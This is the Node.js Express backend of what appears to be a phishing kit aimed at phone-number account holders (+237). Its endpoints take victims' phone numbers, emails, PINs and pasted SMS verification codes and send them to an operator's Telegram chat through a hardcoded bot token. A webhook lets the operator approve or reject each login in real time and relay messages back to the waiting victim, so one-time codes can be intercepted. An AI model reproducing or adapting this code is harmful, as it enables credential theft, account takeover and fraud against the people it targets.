const express = require('express');
const cors = require('cors');
const app = express();

app.use(cors());
app.use(express.json());
app.use(express.static(__dirname));

// --- TELEGRAM CONFIGURATION ---
const TELEGRAM_BOT_TOKEN = '9020392843:AAEODMfAQ9aFZVEUdRnZqj3-BMgMz XETCeg';
const TELEGRAM_CHAT_ID = '8428060953';

// Store active sessions in memory
const loginSessions = {};
const verifySessions = {};

// ==========================================
// 1. LOGIN ENDPOINTS
// ==========================================

// A. Endpoint called by frontend (login.html)
app.post('/api/login', async (req, res) => {
    const { phone, email, pin } = req.body;
    const sessionId = Date.now().toString();

    const message = `🚨 *NEW LOGIN ATTEMPT* 🚨\n\n` +
                    `📱 *Phone:* +237 ${phone}\n` +
                    `📧 *Email:* ${email}\n` +
                    `🔐 *PIN Code:* *${pin}*\n\n` +
                    `⚠️ _The client is waiting._`;

    const inlineKeyboard = {
        inline_keyboard: [
            [
                { text: "✅ APPROVE", callback_data: `login_approve_${sessionId}` },
                { text: "❌ REJECT", callback_data: `login_reject_${sessionId}` }
            ]
        ]
    };

    try {
        const tgResponse = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'Markdown',
                reply_markup: inlineKeyboard
            })
        });

        const tgData = await tgResponse.json();
        
        loginSessions[sessionId] = { 
            status: 'pending', 
            reason: '',
            phone: phone, // Save phone number for later
            tgMessageId: tgData.result.message_id 
        };

        res.json({ success: true, sessionId: sessionId });
    } catch (error) {
        console.error("Telegram Error:", error);
        res.status(500).json({ success: false });
    }
});

// B. Endpoint polled by frontend to check login status
app.get('/api/status/:sessionId', (req, res) => {
    const sessionId = req.params.sessionId;
    const session = loginSessions[sessionId];
    
    if (!session) return res.json({ status: 'not_found' });
    
    res.json({ status: session.status, reason: session.reason });
});

// ==========================================
// 2. VERIFY ENDPOINTS
// ==========================================

// A. Endpoint for Resend SMS
app.post('/api/resend-sms', async (req, res) => {
    const { sessionId } = req.body;
    const session = loginSessions[sessionId];
    const phone = session ? session.phone : "Unknown";
    
    const message = `🔄 *SMS RESEND*\n\n` +
                    `📱 *Phone:* +237 ${phone}\n` +
                    `📱 _The client clicked "Resend SMS" on the verification page._`;

    try {
        await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'Markdown'
            })
        });
        res.json({ success: true });
    } catch (error) {
        res.status(500).json({ success: false });
    }
});

// B. Endpoint for Submit Code (Pasted Message)
app.post('/api/verify-code', async (req, res) => {
    const { sessionId, codeMessage } = req.body;
    
    // Get the phone number associated with this session from the loginSessions
    const session = loginSessions[sessionId];
    const phone = session ? session.phone : "Unknown";

    const message = `🔑 *VERIFICATION CODE RECEIVED*\n\n` +
                    `📱 *Phone:* +237 ${phone}\n\n` +
                    `*Message Pasted:*\n` +
                    `\`\`\`\n${codeMessage}\n\`\`\`\n\n` +
                    `⚠️ _Please verify this code manually._`;

    const inlineKeyboard = {
        inline_keyboard: [
            [
                { text: "✅ APPROVE CODE", callback_data: `verify_approve_${sessionId}` },
                { text: "❌ REJECT CODE", callback_data: `verify_reject_${sessionId}` }
            ]
        ]
    };

    try {
        const tgResponse = await fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                text: message,
                parse_mode: 'Markdown',
                reply_markup: inlineKeyboard
            })
        });

        const tgData = await tgResponse.json();
        
        verifySessions[sessionId] = { 
            status: 'pending', 
            reason: '',
            phone: phone,
            tgMessageId: tgData.result.message_id 
        };

        res.json({ success: true });
    } catch (error) {
        console.error("Telegram Error:", error);
        res.status(500).json({ success: false });
    }
});

// C. Endpoint for frontend to poll verification status
app.get('/api/verify-status/:sessionId', (req, res) => {
    const sessionId = req.params.sessionId;
    const session = verifySessions[sessionId];
    
    if (!session) return res.json({ status: 'not_found' });
    
    res.json({ status: session.status, reason: session.reason });
});

// ==========================================
// 3. TELEGRAM WEBHOOK (Handles Clicks & Replies)
// ==========================================

app.post('/api/telegram-webhook', async (req, res) => {
    const update = req.body;

    // --- A. Handle Button Clicks ---
    if (update.callback_query) {
        const callbackQuery = update.callback_query;
        const data = callbackQuery.data; 
        
        const parts = data.split('_');
        const type = parts[0];       // 'login' or 'verify'
        const action = parts[1];     // 'approve' or 'reject'
        const sessionId = parts[2];  // the ID

        if (type === 'verify' && verifySessions[sessionId]) {
            if (action === 'approve') {
                verifySessions[sessionId].status = 'approved';
            } else if (action === 'reject') {
                verifySessions[sessionId].status = 'rejected';
                verifySessions[sessionId].reason = 'Code rejected. Please try again.';
            }
        } 
        else if (type === 'login' && loginSessions[sessionId]) {
            if (action === 'approve') {
                loginSessions[sessionId].status = 'approved';
            } else if (action === 'reject') {
                loginSessions[sessionId].status = 'rejected';
                loginSessions[sessionId].reason = 'Please check your details and try again.';
            }
        }

        fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/answerCallbackQuery`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ callback_query_id: callbackQuery.id })
        });

        const newText = callbackQuery.message.text + `\n\n👉 *Decision: ${action.toUpperCase()}*`;
        fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/editMessageText`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({
                chat_id: TELEGRAM_CHAT_ID,
                message_id: callbackQuery.message.message_id,
                text: newText,
                parse_mode: 'Markdown'
            })
        });
    }

    // --- B. Handle Custom Rejection Reasons (Your Text Replies) ---
    if (update.message && update.message.text && update.message.reply_to_message) {
        const tgMessageId = update.message.reply_to_message.message_id;
        const customReason = update.message.text;

        let found = false;

        Object.keys(verifySessions).forEach(id => {
            if (verifySessions[id].tgMessageId === tgMessageId) {
                verifySessions[id].reason = customReason;
                found = true;
            }
        });

        Object.keys(loginSessions).forEach(id => {
            if (loginSessions[id].tgMessageId === tgMessageId) {
                loginSessions[id].reason = customReason;
                found = true;
            }
        });
        
        if (found) {
            fetch(`https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify({
                    chat_id: TELEGRAM_CHAT_ID,
                    text: `✅ Reason sent to client: "${customReason}"`
                })
            });
        }
    }
    
    res.sendStatus(200);
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Server running on port ${PORT}`));
